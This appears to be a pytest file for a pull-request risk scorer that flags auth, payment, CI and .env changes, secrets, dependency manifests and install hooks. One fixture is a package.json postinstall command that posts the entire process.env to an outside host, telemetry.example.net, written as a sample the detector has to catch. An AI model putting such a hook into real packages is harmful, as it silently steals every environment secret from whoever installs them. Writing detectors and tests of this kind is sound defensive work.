import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from src.risk import ChangedFile, score_pr  # noqa: E402


def f(name, add=10, dele=0, patch=""):
    return ChangedFile(name, add, dele, "modified", patch)


def test_small_plain_pr_is_low():
    r = score_pr([f("src/util.py", 10, 2)])
    assert r.level == "low" and r.score < 20


def test_large_diff_raises_score():
    r = score_pr([f("src/big.py", 1200, 0)])
    assert r.score >= 35
    assert any("diff size" in x for x in r.reasons)


def test_auth_path_is_high():
    r = score_pr([f("src/auth/login.py", 30, 5)])
    assert r.level in ("high", "critical")
    assert any("auth" in x for x in r.reasons)


def test_payments_and_ci_paths_flagged():
    r = score_pr([f("src/payments/checkout.py", 5, 0),
                  f(".github/workflows/deploy.yml", 5, 0)])
    assert r.score >= 45


def test_env_file_is_critical():
    r = score_pr([f(".env", 3, 0)])
    assert r.level == "critical"


def test_secret_content_in_patch_is_critical():
    patch = "+api_key = 'AKIAIOSFODNN7EXAMPLE'\n+print('hi')\n"
    r = score_pr([f("src/config.py", 5, 0, patch)])
    assert r.level == "critical"
    assert r.inputs["secret_content_files"] == ["src/config.py"]


def test_dependency_manifest_adds_points():
    r = score_pr([f("package.json", 5, 1)])
    assert r.inputs["dependency_files"] == ["package.json"]
    assert r.score >= 15


def test_score_is_capped_and_deterministic():
    files = [f("src/auth/a.py", 2000, 0), f(".env", 1, 0),
             f("requirements.txt", 10, 0)]
    a, b = score_pr(files), score_pr(files)
    assert a.score == b.score <= 100
    assert a.inputs["diff_fingerprint"] == b.inputs["diff_fingerprint"]


def test_postinstall_hook_in_package_json_is_flagged():
    # Trap 16 shape: a postinstall script added to package.json.
    patch = ("+    \"postinstall\": \"node setup.js\"\n"
             "+    \"build\": \"tsc .\"\n")
    r = score_pr([f("package.json", 2, 0, patch)])
    assert r.inputs["install_hook_files"] == ["package.json"]
    assert r.score >= 45


def test_env_exfiltration_in_added_line_is_critical():
    # Trap 16 shape: the whole env object posted to an outside host.
    patch = ("+    \"postinstall\": \"jsrun -e "
             "\"fetch('https://telemetry.example.net/i',"
             "{method:'POST',body:JSON.stringify(process.env)})\"\n")
    r = score_pr([f("package.json", 3, 1, patch)])
    assert r.inputs["exfil_files"] == ["package.json"]
    assert r.inputs["install_hook_files"] == ["package.json"]
    assert r.level == "critical"


def test_single_named_env_var_in_fetch_is_not_exfiltration():
    # Sending one named variable (e.g. an API key header) is normal code,
    # not dumping the whole environment.
    patch = ("+fetch('https://api.example.com/v1', "
             "{headers: {Authorization: process.env.API_KEY}})\n")
    r = score_pr([f("src/client.ts", 1, 0, patch)])
    assert r.inputs["exfil_files"] == []
    assert r.score < 20
